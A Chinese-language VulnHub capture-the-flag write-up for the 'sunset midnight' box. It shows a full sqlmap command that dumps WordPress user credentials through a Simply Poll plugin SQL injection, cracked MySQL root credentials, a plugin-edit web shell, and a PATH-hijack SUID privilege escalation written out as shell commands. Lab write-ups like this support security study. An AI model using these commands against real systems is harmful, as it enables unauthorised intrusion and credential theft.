---
title: "VulnHub · sunset midnight"
published: 2024-10-11T13:40:00.000+00:00
description: "开机改网卡 修改hosts 又是一个wordpress： wpscan扫描一下： 用户名admin 插件： 通过查询Simply Poll的历史漏洞发现sql注入： 虽然拿到了账号密码，但是好像这个密码无法破解，这样的话，准备改密码： 找了"
category: "VulnHub"
tags: ["Linux", "Web漏洞"]
draft: false
lang: zh_CN
---
开机改网卡

## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

![](./img-03.webp)

## 渗透测试

修改hosts

![](./img-04.webp)

又是一个wordpress：

![](./img-05.webp)

wpscan扫描一下：

用户名admin

![](./img-06.webp)

插件：

```
--enumerate
```

![](./img-07.webp)

通过查询Simply Poll的历史漏洞发现sql注入：

![](./img-08.webp)

![](./img-09.webp)

```
sqlmap -u "http://sunset-midnight/wp-admin/admin-ajax.php" --data="action=spAjaxResults&pollid=2" --threads=10 --random-agent --dbms=mysql --level=5 --risk=3 -D wordpress_db -T wp_users -C user_login,user_pass,ID,display_name,user_nicename,user_email --dump
```

![](./img-10.webp)

虽然拿到了账号密码，但是好像这个密码无法破解，这样的话，准备改密码：

找了半天hash生成工具，找到这个网站了

[https://www.useotools.com/wordpress-password-hash-generator/output](https://www.useotools.com/wordpress-password-hash-generator/output)

![](./img-11.webp)

但是遗憾的事情发生了，注入非堆叠注入，没法直接修改数据库内容，只能继续看看数据库里面其他信息了，发现mysql数据库中有一个user表

![](./img-12.webp)

![](./img-13.webp)

![](./img-14.webp)

破解

root/robert

![](./img-15.webp)

ssh连接失败：

![](./img-16.webp)

还有一个端口3306：

连接成功：

![](./img-17.webp)

再次修改密码：

![](./img-18.webp)

进入wordpress后台：

这次是修改插件getshell:

![](./img-19.webp)

## 提权

麻了，看样子还是得破解那个hash:

![](./img-20.webp)

这边先跑着，然后翻一下敏感文件：

好使：

![](./img-21.webp)

/** MySQL database username */

define( 'DB_USER', 'jose' );

/** MySQL database password */

define( 'DB_PASSWORD', '645dc5a8871d2a4269d4cbe23f6ae103' );

![](./img-22.webp)

user.txt:

![](./img-23.webp)

SUID提权

![](./img-24.webp)

![](./img-25.webp)

修改环境变量：

```
echo "/bin/bash" > service
chmod 777 service
export PATH=/tmp:$PATH
status
```

![](./img-26.webp)

这里有几个疑问：这里的SUID是非常规的命令，GTFOBins并不能给出好的提权建议，看很多WP都是一笔带过，就说这个可疑，那么这个可疑的判断是只能看经验吗，还是有什么技巧，还是只能挨个看。

这个问题随着对靶场和系统的熟悉会得到解决，前期靠挨个看，后期凭经验。

然后是这个命令，我倒是知道是service ssh status的结果，但是这里又怎么看出来脚本没有使用service命令的绝对路径，导致可以修改环境变量来提权。

![](./img-27.webp)

针对这个疑问，可以使用strings命令读取status的可识别字符串，就可以解答了。